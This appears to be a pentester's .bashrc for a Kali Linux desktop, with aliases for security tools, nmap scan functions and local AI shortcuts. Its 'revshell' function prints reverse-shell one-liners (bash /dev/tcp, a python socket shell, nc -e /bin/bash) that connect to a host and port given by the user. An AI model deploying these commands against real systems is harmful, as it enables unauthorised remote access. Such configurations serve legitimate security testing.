# ── Kali Linux Full Desktop — .bashrc ──────────────────────────────────────────

export PATH="/root/.local/bin:/root/.npm-global/bin:/usr/local/go/bin:/root/go/bin:$PATH"
export TERM=xterm-256color
export EDITOR=nvim
export VISUAL=nvim
export OLLAMA_HOST="0.0.0.0:11434"

# Starship prompt
if command -v starship &>/dev/null; then
  eval "$(starship init bash)"
else
  PS1='\[\033[1;32m\]┌──(\[\033[1;34m\]root㉿kali\[\033[1;32m\])-[\[\033[0;1m\]\w\[\033[1;32m\]]\n\[\033[1;32m\]└─\[\033[1;31m\]#\[\033[0m\] '
fi

# ── Aliases ────────────────────────────────────────────────────────────────────
alias ls='ls --color=auto'
alias ll='ls -lahF --color=auto'
alias la='ls -A'
alias l='ls -CF'
alias grep='grep --color=auto'
alias cls='clear'
alias ..='cd ..'
alias ...='cd ../..'

# Tools
alias ff='fastfetch'
alias vi='nvim'
alias bat='bat --style=auto'
alias fd='fdfind'
alias py='python3'
alias pip='pip3'

# Network
alias myip='curl -s ifconfig.me'
alias ports='ss -tulpn'
alias listening='netstat -tlnp'

# Kali shortcuts
alias msf='msfconsole'
alias burp='burpsuite'
alias wshark='wireshark'
alias nse='ls /usr/share/nmap/scripts/ | grep'

# Ollama / AI
alias hermes='ollama run hermes3'
alias claude-code='claude'
alias models='ollama list'

# Wordlists
alias rockyou='ls /usr/share/wordlists/rockyou* 2>/dev/null || echo "run: gzip -d /usr/share/wordlists/rockyou.txt.gz"'
alias wlists='ls /usr/share/wordlists/'

# Docker
alias dk='docker'
alias dkps='docker ps'
alias dkimg='docker images'

# ── Functions ──────────────────────────────────────────────────────────────────

# Quick nmap
function qscan() {
  nmap -sV -sC -T4 --open -oN scan_${1//\//_}.txt "$1"
  echo "[*] Saved to scan_${1//\//_}.txt"
}

# Full nmap
function fscan() {
  nmap -sV -sC -p- -T4 --open -oN fullscan_${1//\//_}.txt "$1"
  echo "[*] Full scan saved to fullscan_${1//\//_}.txt"
}

# Extract any archive
function extract() {
  case "$1" in
    *.tar.bz2) tar xjf "$1" ;; *.tar.gz) tar xzf "$1" ;; *.tar.xz) tar xJf "$1" ;;
    *.zip) unzip "$1" ;; *.7z) 7z x "$1" ;; *.rar) unrar x "$1" ;;
    *) echo "Unknown format: $1" ;;
  esac
}

# Webserver
function serve() {
  local port=${1:-8000}
  python3 -m http.server "$port"
}

# Reverse shell generator
function revshell() {
  echo "# Bash"
  echo "bash -i >& /dev/tcp/${1}/${2} 0>&1"
  echo ""
  echo "# Python3"
  echo "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"${1}\",${2}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\"])'  "
  echo ""
  echo "# Netcat"
  echo "nc -e /bin/bash ${1} ${2}"
}

# Chat with Hermes inline
function chat() {
  ollama run hermes3 "$*"
}

# ── Banner ────────────────────────────────────────────────────────────────────
if command -v fastfetch &>/dev/null; then
  fastfetch
fi

echo ""
echo -e "\033[1;32m[Tools]\033[0m  msf · nmap · sqlmap · hydra · burp · john · hashcat · wireshark"
echo -e "\033[1;34m[AI   ]\033[0m  hermes (ollama run hermes3) · claude-code"
echo -e "\033[1;36m[Editors]\033[0m  nvim · mousepad · code-server (http://localhost:8443)"
echo -e "\033[1;33m[Funcs]\033[0m  qscan <ip> · fscan <ip> · revshell <ip> <port> · serve [port]"
echo ""
